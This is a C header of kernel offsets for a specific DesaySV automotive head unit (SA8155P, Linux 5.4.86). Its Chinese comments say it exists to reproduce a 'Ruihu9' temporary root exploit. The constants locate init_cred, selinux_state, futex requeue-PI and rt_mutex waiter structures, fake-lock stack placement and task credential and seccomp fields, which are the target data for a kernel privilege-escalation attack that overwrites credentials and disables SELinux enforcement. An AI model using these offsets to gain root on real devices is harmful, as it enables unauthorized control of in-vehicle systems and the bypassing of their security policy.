/* kernel_offsets.h -- DesaySV g7ph_t18p / SA8155P / 5.4.86-qgki
 *                    build eng.ici2.20250417.180816
 *
 * 由 boot_patched_07z.img -> kernel Image -> vmlinux-to-elf 恢复符号后计算：
 *   偏移 = 符号地址 - _text(0xffffffc010080000)
 *
 * 本文件只包含常量；用于复现 Ruihu9 临时 root 的偏移。
 */
#ifndef GHOSTLOCK54_KERNEL_OFFSETS_H
#define GHOSTLOCK54_KERNEL_OFFSETS_H

#include <stdint.h>

#define LINK_TEXT UINT64_C(0xffffffc010080000)

#define OFF_INIT_TASK             UINT64_C(0x022312C0)
#define OFF_INIT_CRED             UINT64_C(0x0223CC00)
#define OFF_SELINUX_STATE         UINT64_C(0x023FA258)
#define OFF_LOG_BUF               UINT64_C(0x023A0AEC)
#define OFF_TASK_STATE            UINT64_C(0x004CB5B4)
#define OFF_FUTEX_WAIT_REQUEUE_PI UINT64_C(0x002C0AF0)
#define OFF_KALLSYMS_LOOKUP_NAME  UINT64_C(0x002CFCC8)
#define OFF_SEL_READ_ENFORCE      UINT64_C(0x006912DC)

#define SELINUX_ENFORCING_OFF     UINT64_C(0x1)

#define TASK_PI_LOCK              UINT64_C(0x80C)
#define TASK_PI_WAITERS           UINT64_C(0x818)
#define TASK_PI_WAITERS_LEFTMOST  UINT64_C(0x820)
#define TASK_PI_BLOCKED_ON        UINT64_C(0x830)
#define TASK_CRED                 UINT64_C(0x740)
#define TASK_REAL_CRED            UINT64_C(0x738)
#define TASK_SECCOMP              UINT64_C(0x7E8)

#define WAITER_TREE_ENTRY         UINT64_C(0x00)
#define WAITER_PI_TREE_ENTRY      UINT64_C(0x18)
#define WAITER_TASK               UINT64_C(0x30)
#define WAITER_LOCK               UINT64_C(0x38)
#define WAITER_PRIO               UINT64_C(0x40)
#define WAITER_DEADLINE           UINT64_C(0x48)
#define WAITER_SIZE               UINT64_C(0x50)

#define STACK_H_LOW14             UINT64_C(0x3E70)
#define WAITER_FROM_H             UINT64_C(0x198)
#define FPSIMD_BASE_FROM_H        UINT64_C(0x2E0)
#define STAMP_VREGS_OFF           UINT64_C(0x148)
#define FAKE_LOCK_FROM_H          UINT64_C(0x2D8)
#define FAKE_LOCK_VREGS_OFF       UINT64_C(0x08)
#define FAKE_LOCK_SPAN            UINT64_C(0x58)

#define TEXT_LOW21                UINT64_C(0x80000)
#define SELINUX_STATE_LOW21       UINT64_C(0x1FA258)
#define SEL_READ_ENFORCE_SAMPLE_LOW21 UINT64_C(0x91334)

#define LOG_BUF_SIZE              UINT64_C(0x40000)

#endif
